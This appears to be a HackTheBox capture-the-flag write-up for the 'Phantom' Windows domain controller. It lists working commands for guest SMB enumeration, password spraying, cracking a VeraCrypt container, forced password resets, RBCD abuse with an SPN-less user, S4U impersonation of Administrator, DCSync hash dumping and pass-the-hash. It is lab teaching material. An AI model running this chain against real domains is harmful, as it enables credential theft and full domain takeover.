# Phantom Writeup

## Machine Information

| Machine | Phantom |
|---|---|
| OS | Windows Server 2022 Build 20348 |
| Difficulty | Medium |
| Target | 10.129.234.63 (`DC.phantom.vl`, domain `phantom.vl`) |


> [!Note]
> This is a complete walkthrough of the machine, including the dead ends, wrong turns, and retries I hit along the way. enjoy...

---

## Enumeration

### Nmap

I opened with a service scan against the domain controller.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-19 03:49:53Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: phantom.vl)
445/tcp   open  microsoft-ds?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: phantom.vl)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

SMB signing was enabled and required, and the clock was about two minutes off something to keep in mind for Kerberos later.

### Guest SMB and the Public Share

Guest authentication worked.

```bash
nxc smb $ip -u guest -p ''
nxc smb $ip -u guest -p '' --shares
```

```
SMB  10.129.234.63  445  DC  [+] phantom.vl\guest:
SMB  10.129.234.63  445  DC  Share              Permissions  Remark
SMB  10.129.234.63  445  DC  -----              -----------  -------
SMB  10.129.234.63  445  DC  ADMIN$                          Remote Admin
SMB  10.129.234.63  445  DC  C$                              Default share
SMB  10.129.234.63  445  DC  Departments Share
SMB  10.129.234.63  445  DC  IPC$               READ         Remote IPC
SMB  10.129.234.63  445  DC  NETLOGON                        Logon server share
SMB  10.129.234.63  445  DC  Public             READ
SMB  10.129.234.63  445  DC  SYSVOL                          Logon server share
```

The `Public` share held a single file, `tech_support_email.eml`.

```bash
smbclient -N //$ip/Public
smb: \> dir
smb: \> get tech_support_email.eml
```

```
tech_support_email.eml  A  14565  Sat Jul  6 23:08:43 2024
getting file \tech_support_email.eml of size 14565 as tech_support_email.eml
```

![Guest Share Listing and Email Download](./images/public_shares.png)

`file` identified it as a MIME multipart message with a base64-encoded PDF attachment.

```bash
file tech_support_email.eml
```

```
tech_support_email.eml: multipart/mixed; boundary="===============6932979162079994354==", ASCII text
```

The relevant part of the message body is below. The full base64 payload is elided here for readability; it starts with `JVBERi0xLjcK` and ends with `JUVPRgo=`.

```text
From: alucas@phantom.vl
To: techsupport@phantom.vl
Subject: New Welcome Email Template for New Employees

--===============6932979162079994354==
Content-Type: text/plain; charset="us-ascii"

Dear Tech Support Team,

I have finished the new welcome email template for onboarding new employees.
Please find attached the example template.

--===============6932979162079994354==
Content-Type: application/pdf
Content-Transfer-Encoding: base64
Content-Disposition: attachment; filename="welcome_template.pdf"

JVBERi0xLjcKJcOkw7zDtsOfCjIgMCBvYmoK...
[... 180 lines of base64 ...]
JUVPRgo=
--===============6932979162079994354==--
```

I extracted only the base64 lines and decoded them to the attachment.

```bash
sed -n '29,208p' tech_support_email.eml | tr -d '\r' | base64 -d > welcome_template.pdf
file welcome_template.pdf
xxd -l 8 welcome_template.pdf
```

```
welcome_template.pdf: PDF document, version 1.7, 1 page(s)
00000000: 2550 4446 2d31 2e37                      %PDF-1.7
```

CyberChef works just as well paste from `JVBERi0xLjcK` through `JUVPRgo=`, use **From Base64**, then **Save to file** on the output. Copying the rendered output into a text editor corrupts the binary, so the save button matters.

![CyberChef From Base64 With Save To File](./images/save_file.png)

The decoded PDF contained a welcome template with a password.

```text
Welcome to Phantom!
Dear <NAME>
We are excited to have you on board.
Below are your user credentials:
Username: <USERNAME>
Password: Ph4nt0m@5t4rt!
...
Best regards,
The Phantom Team
```

![Decoded Welcome Template PDF](./images/pdf_decode.png)

---

## Initial Foothold

### Credential Reuse to ibryant

I brute-forced the RID space, filtered out the user objects, and sprayed the PDF password across all of them.

```bash
nxc smb $ip -u 'guest' -p '' --rid-brute > rid.txt
grep '(SidTypeUser)' rid.txt | cut -d'\' -f2 | cut -d' ' -f1 > valid_user.txt
nxc smb $ip -u valid_user.txt -p 'Ph4nt0m@5t4rt!' --continue-on-success
```

```
[-] phantom.vl\Administrator:Ph4nt0m@5t4rt! STATUS_LOGON_FAILURE
[-] phantom.vl\svc_sspr:Ph4nt0m@5t4rt! STATUS_LOGON_FAILURE
[-] phantom.vl\wsilva:Ph4nt0m@5t4rt! STATUS_LOGON_FAILURE
[+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
```

Out of thirty accounts, only `ibryant` accepted it.

![Password Spray With the PDF Password](./images/pw_spray.png)

LDAP and RDP accepted the same credentials, but WinRM rejected them.

```bash
nxc ldap $ip -u ibryant -p $pw
nxc rdp $ip -u ibryant -p $pw
nxc winrm $ip -u ibryant -p $pw
```

```
LDAP  [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
RDP   [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
WINRM [-] phantom.vl\ibryant:Ph4nt0m@5t4rt!
```

### The VeraCrypt Container

As `ibryant`, the `Departments Share` became readable and exposed `Finance`, `HR`, and `IT` folders. The IT folder contained software installers and an `IT\Backup` folder with a 12 MB file named `IT_BACKUP_201123.hc`.

```bash
smbclient "//$ip/Departments Share" -U 'ibryant%Ph4nt0m@5t4rt!'
smb: \> cd IT\Backup
smb: \IT\Backup\> dir
```

```
IT_BACKUP_201123.hc  A  12582912  Sun Jul  7 01:04:14 2024
```

```bash
smb: \IT\Backup\> get IT_BACKUP_201123.hc
smb: \IT\> get veracrypt-1.26.7-Ubuntu-22.04-amd64.deb
```

The `.hc` file is a VeraCrypt container. I converted its header to hashcat format.

```bash
veracrypt2hashcat.py IT_BACKUP_201123.hc > vc.hash
head -c 80 vc.hash
```

```
$veracrypt$65bc2466b1604b15a24008d9e3e49a63f4ec7318eea9a9e11eff3943356abf283f4...
```

The box description hinted at a short custom wordlist built from the company name plus simple mutations like a year and a special character, so I built exactly that instead of reaching for a huge dictionary.

```bash
cat > words.txt <<'EOF'
Phantom
phantom
PHANTOM
PhantomVL
phantom.vl
Ph4nt0m
Phantom2024
Phantom2025
Ph4nt0m2024
Phantom2024!
Phantom@2024
EOF

cat > mut.rule <<'EOF'
:
$2$0$2$4
$2$0$2$5
$!
$@
$#
$2$0$2$4$!
$2$0$2$4$@
s/a/4/
s/a/4/$2$0$2$4
EOF
```

I also generated a combined rule file covering years 2010 to 2026 crossed with several special characters, using the small generator shown here.

```python
specials = "!@#$%&*"
with open('combo.rule', 'w') as f:
    f.write(':\n')
    for s in specials:
        f.write('$' + s + '\n')
    for y in range(2010, 2027):
        app = ''.join('$' + c for c in str(y))
        f.write(app + '\n')
        for s in specials:
            f.write(app + '$' + s + '\n')
```

I previewed the generated candidates before spending time on the real attack.

```bash
hashcat -m 29421 -a 0 --stdout words.txt -r combo.rule | head -20
```

```
Phantom
Phantom!
Phantom@
Phantom#
Phantom$
Phantom%
Phantom&
Phantom*
Phantom2010
Phantom2010!
Phantom2010@
Phantom2010#
Phantom2010$
...
```

The mode number came from browsing the hashcat example hashes and matching the `$veracrypt$` format. The relevant family is `29421` is VeraCrypt SHA512 with XTS 512 bit.

![VeraCrypt Hashcat Mode Reference](./images/hashcat_example.png)

```bash
hashcat -m 29421 -a 0 vc.hash words.txt -r combo.rule
```

```
$veracrypt$65bc2466b1604b15...eceec9:Phantom2023!
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 29421 (VeraCrypt SHA512 + XTS 512 bit)
Time.Started.....: Sat Dec 19 17:20:47 2026 (39 secs)
Recovered........: 1/1 (100.00%) Digests
Progress.........: 1584/1584 (100.00%)
```

The container password was `Phantom2023!`.

![VeraCrypt Password Cracked](./images/cracked.png)

I installed the VeraCrypt package from the share and mounted the container.

```bash
sudo veracrypt --text --mount \
  /home/wakamiya/VirtualLab/HTB/Phantom/IT_BACKUP_201123.hc \
  /mnt/veracrypt1
```

```
Enter password for ...IT_BACKUP_201123.hc:
Enter PIM for ...IT_BACKUP_201123.hc:
Enter keyfile [none]:
Protect hidden volume (if any)? (y=Yes/n=No) [No]: n
```

PIM and keyfile were left at their defaults. The mounted volume held eleven files.

```bash
tree /mnt/veracrypt1
```

```
/mnt/veracrypt1
├── $RECYCLE.BIN
│   └── desktop.ini
├── azure_vms_0805.json
├── azure_vms_1023.json
├── azure_vms_1104.json
├── azure_vms_1123.json
├── splunk_logs_1003
├── splunk_logs_1102
├── splunk_logs1203
├── System Volume Information
│   └── WPSettings.dat
├── ticketing_system_backup.zip
└── vyos_backup.tar.gz

3 directories, 11 files
```

### Filtering the Huge Router Backup

`vyos_backup.tar.gz` contains tens of thousands of entries, so I filtered the listing instead of extracting everything.

```bash
tar -tzf vyos_backup.tar.gz | wc -l
tar -tzf vyos_backup.tar.gz | grep -v '/$' | head -50
tar -tzf vyos_backup.tar.gz | grep -iE 'sstp|vpn|openvpn|tunnel|ssl'
tar -xzOf vyos_backup.tar.gz config/config.boot | grep -n -i -C5 sstp
```

The last command printed the SSTP VPN block from the router config, which included a local user and password.

```
154-vpn {
155:    sstp {
156-        authentication {
157-            local-users {
158-                username lstanley {
159:                    password "gB6XTcqVP5MlP7Rc"
160-                }
161-            }
162-            mode "local"
163-        }
164-        client-ip-pool SSTP-POOL {
165-            range "10.0.0.2-10.0.0.100"
168-        gateway-address "10.0.0.1"
169-        ssl {
170-            ca-certificate "CA"
171-            certificate "Server"
172-        }
173-    }
174-}
```

SSTP is the Secure Socket Tunneling Protocol VPN, so `gB6XTcqVP5MlP7Rc` was worth spraying.

![Router Config SSTP Block](./images/enum_file.png)

### svc_sspr and the User Flag

I sprayed the SSTP password across the same user list. Only one account accepted it.

```bash
nxc smb $ip -u valid_user.txt -p $pw --continue-on-success
```

```
[-] phantom.vl\Administrator:gB6XTcqVP5MlP7Rc STATUS_LOGON_FAILURE
[-] phantom.vl\wsilva:gB6XTcqVP5MlP7Rc STATUS_LOGON_FAILURE
[+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
```

![Password Spray With the SSTP Password](./images/pw_spray2.png)

WinRM accepted it, so I got a shell and the user flag.

```bash
nxc winrm $ip -u svc_sspr -p $pw
evil-winrm-py -i $ip -u svc_sspr -p $pw
type ../Desktop\user.txt
```

```
WINRM  [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc (Pwn3d!)
e15e072dfc6ec10a7868189251b6fff3
```

![User Flag As svc_sspr](./images/user.png)

`whoami /priv` showed `SeMachineAccountPrivilege` enabled, which looked promising at first.

```
Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

---

## Privilege Escalation

### BloodHound Edges

I collected BloodHound data with bloodyAD and inspected the `svc_sspr` node.

```bash
bloodyad --host $ip -u svc_sspr -p $pw get bloodhound
```

```
[+] Dumping SDs: 100% 118/118
[+] Dumping users: 100% 29/29
[+] Dumping computers: 100% 1/1
[+] Dumping groups: 100% 57/57
[+] Bloodhound data saved to 20261219T144636_Bloodhound.zip
```

The graph showed `svc_sspr` with `ForceChangePassword` over `wsilva`, `crose`, and `rnichols`. `wsilva` was a member of the `ICT Security` group, and that group had `AddAllowedToAct` on `DC$`.

![svc_sspr ForceChangePassword Edges](./images/svc_sspr_dacl.png)

![wsilva MemberOf ICT Security With AddAllowedToAct on DC$](./images/wsilva_dacl.png)

I reset `wsilva`'s password and verified it.

```bash
bloodyad --host $ip -u svc_sspr -p $pw set password wsilva 'Password123!'
nxc ldap $ip -u wsilva -p 'Password123!'
```

```
[+] Password changed successfully!
LDAP  [+] phantom.vl\wsilva:Password123!
```

### Machine Account Quota Is Zero

The usual RBCD recipe creates a machine account first, so I checked the quota.

```bash
nxc ldap $ip -u wsilva -p 'Password123!' -M maq
```

```
MAQ  MachineAccountQuota: 0
MAQ  Getting SeMachineAccountPrivilege
MAQ  "Default Domain Controllers Policy" - "Authenticated Users" (S-1-5-11)
```

Even though the privilege appears in GPO, the effective quota is zero, so no computer account could be created. That is why this box is not a standard RBCD path.

![Machine Account Quota 0](./images/maq.png)

I inspected `DC$` itself. It had `TRUSTED_FOR_DELEGATION` and no `msDS-AllowedToActOnBehalfOfOtherIdentity` yet.

```bash
bloodyad --host $ip -u svc_sspr -p $pw get object DC$
```

```
distinguishedName: CN=DC,OU=Domain Controllers,DC=phantom,DC=vl
dNSHostName: DC.phantom.vl
objectSid: S-1-5-21-4029599044-1972224926-2225194048-1000
sAMAccountName: DC$
msDS-SupportedEncryptionTypes: 28
userAccountControl: SERVER_TRUST_ACCOUNT; TRUSTED_FOR_DELEGATION
```

Its SPN list contained `HOST/DC.phantom.vl`, `ldap/DC.phantom.vl`, `TERMSRV/DC.phantom.vl`, and others, but no `cifs/DC.phantom.vl`. That detail mattered later.

![DC$ Object Before RBCD](./images/no_msdsallowpnbehalf.png)

### Writing RBCD With a User Account

Because `wsilva` is in a group with `AddAllowedToAct` on `DC$`, I wrote the delegation entry directly with `wsilva` as the delegate.

```bash
rbcd.py -delegate-from wsilva -delegate-to DC$ -action 'write' \
  -dc-ip $ip phantom.vl/wsilva:'Password123!'
```

```
[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] wsilva can now impersonate users on DC$ via S4U2Proxy
[*]     wsilva (S-1-5-21-4029599044-1972224926-2225194048-1114)
```

I confirmed the entry with both tools.

```bash
nxc ldap $ip -u svc_sspr -p $pw --find-delegation
findDelegation.py phantom.vl/svc_sspr:"$pw" -dc-ip $ip
```

```
AccountName  AccountType  DelegationType              DelegationRightsTo  SPN Exists
-----------  -----------  --------------------------  ------------------  ----------
wsilva       Person       Resource-Based Constrained  DC$                 No
DC$          Computer     Unconstrained               N/A                 Yes
```

`SPN Exists: No` on `wsilva` is the unusual part of this box the delegate is an SPN-less user rather than a machine account.

![Delegation Before the Write](./images/find_deleg2.png)


`findDelegation.py` also showed `DC$` as unconstrained because of `TRUSTED_FOR_DELEGATION`, but that was a separate observation and not the route I used.

### RC4 Through a Hash-Based Password Change

I requested a TGT for `wsilva` using the NT hash derived from the password, then read its session key.

```bash
getTGT.py -hashes :$(pypykatz crypto nt 'Password123!') phantom.vl/wsilva
describeTicket.py "wsilva.ccache" | grep 'Ticket Session Key'
```

```
[*] Saving ticket in wsilva.ccache
[*] Ticket Session Key : 91a17e1f702d51318e0351f477fb35a2
```

The ticket dump also reported AES256 with a warning about a missing key.

```
[*] KeyType : aes256_cts_hmac_sha1_96
[*] Encryption type : aes256_cts_hmac_sha1_96 (etype 18)
[-] Could not find the correct encryption key! Ticket is encrypted with aes256...
```

That is normal when the krbtgt long-term key is not supplied. The session key is the part that matters.


I then changed `wsilva`'s password to that raw NT hash. Setting a hash instead of plaintext means AD does not derive AES keys for the account, so subsequent tickets use RC4.

```bash
changepasswd.py -newhashes :91a17e1f702d51318e0351f477fb35a2 \
  phantom.vl/wsilva:'Password123!'@DC.phantom.vl
```

```
[*] Changing the password of phantom.vl\wsilva
[*] Connecting to DCE/RPC as phantom.vl\wsilva
[*] Password was changed successfully.
[!] User might need to change their password at next logon because we set hashes
```

### S4U2Self and S4U2Proxy

With the TGT in `wsilva.ccache` and the RBCD entry in place, I asked for a ticket as Administrator to `host/DC.phantom.vl`. I used an SPN that actually exists on `DC$` the machine has no `cifs/DC.phantom.vl` entry, which is why the usual `cifs` target does not apply here.

```bash
KRB5CCNAME=wsilva.ccache getST.py -u2u -impersonate "Administrator" \
  -spn "host/DC.phantom.vl" -k -no-pass "phantom.vl/wsilva"
```

```
[*] Impersonating Administrator
[*] Requesting S4U2self+U2U
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@host_DC.phantom.vl@PHANTOM.VL.ccache
```

`-u2u` is S4U2Self against the account itself, and the second request is S4U2Proxy to the target SPN. The KDC allowed it because `DC$` lists `wsilva` in `msDS-AllowedToActOnBehalfOfOtherIdentity`. The resulting ccache is a legitimate ticket minted by the KDC, not a forged one.

![S4U Impersonation Result](./images/impersonate.png)

---

## Root

### DCSync and SYSTEM Shell

I used the Administrator ccache to run DCSync through NetExec.

```bash
nxc smb DC.phantom.vl --use-kcache --ntds
```

```
SMB  [+] phantom.vl\Administrator from ccache (Pwn3d!)
SMB  [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB  Administrator:500:aad3b435b51404eeaad3b435b51404ee:aa2abd9db4f5984e657f834484512117:::
SMB  krbtgt:502:aad3b435b51404eeaad3b435b51404ee:de0c6c1bf90cdc90ed73c2b765793df6:::
SMB  DC$:1000:aad3b435b51404eeaad3b435b51404ee:648605bbb93c66d7754580cb850957fc:::
SMB  [+] Dumped 30 NTDS hashes ... of which 29 were added to the database
```

The Administrator hash is `aa2abd9db4f5984e657f834484512117`.

![DCSync With the Impersonated Ticket](./images/dcsync.png)

Pass-the-hash into WinRM gave a shell as Administrator and the root flag.

```bash
evil-winrm-py -i $ip -u Administrator -H aa2abd9db4f5984e657f834484512117
type ../DEsktop\root.txt
```

```
[*] Connecting to '10.129.234.63:5985' as 'Administrator'
44a331993cb69c0bcdb89ed9d41c9cad
```

![Root Flag](./images/root.png)

---

## Lessons Learned

**A base64 attachment is not encryption.** The email attachment was just MIME encoding, and decoding it produced a PDF with usable credentials. Always decode before deciding a share is empty.

**Password reuse is a chain multiplier.** Both the first and second footholds came from spraying one recovered password across every user, and each time only one account accepted it.

**A hint-shaped wordlist beats a giant one.** The VeraCrypt volume fell in 39 seconds with eleven base words and a small mutation rule file, exactly because the box told me to keep it short and company-specific.

**Filter before extracting.** The VyOS backup held tens of thousands of paths. Listing and grepping for `sstp` led straight to the VPN password without unpacking the archive.

**Zero machine account quota changes the RBCD recipe.** With MAQ at zero, I could not create the usual computer account, so I used the SPN-less user `wsilva` as the delegate. That is the non-standard part of this box.

**A hash-based password change removes AES keys.** Setting an NT hash through `changepasswd.py -newhashes` leaves the account without Kerberos AES keys, which is why the next tickets used RC4 and the whole S4U chain worked.

**The target SPN must exist on the delegation target.** `DC$` had no `cifs/DC.phantom.vl` entry, so `host/DC.phantom.vl` was the correct S4U2Proxy target.

---

## Tools & References

| Tool | Purpose |
|---|---|
| **nmap** | Port and service enumeration |
| **NetExec (`nxc`)** | SMB/LDAP/RDP/WinRM checks, RID brute force, password spray, share listing, MAQ and delegation checks, DCSync |
| **smbclient** | Manual share browsing and file download |
| **hashcat** | VeraCrypt hash cracking with a custom wordlist and rules |
| **veracrypt2hashcat** | Extract the VeraCrypt header as a hashcat hash |
| **VeraCrypt** | Mount the encrypted container |
| **CyberChef** | Manual base64 decoding with save-to-file |
| **pypykatz** | Derive an NT hash from a plaintext password |
| **bloodyAD** | BloodHound collection, password reset, object attribute queries |
| **Impacket (`rbcd.py`, `getTGT.py`, `getST.py`, `describeTicket.py`, `changepasswd.py`, `findDelegation.py`)** | RBCD write, ticket requests, ticket inspection, hash-based password change, delegation enumeration |
| **evil-winrm-py** | Interactive WinRM shell with password or hash |
| **tar** | List and read individual files from the router backup |

**References:**

- [The Hacker Recipes - RBCD on SPN-less users](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd#rbcd-on-spn-less-users)
- [Hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [Impacket GitHub Repository](https://github.com/fortra/impacket)
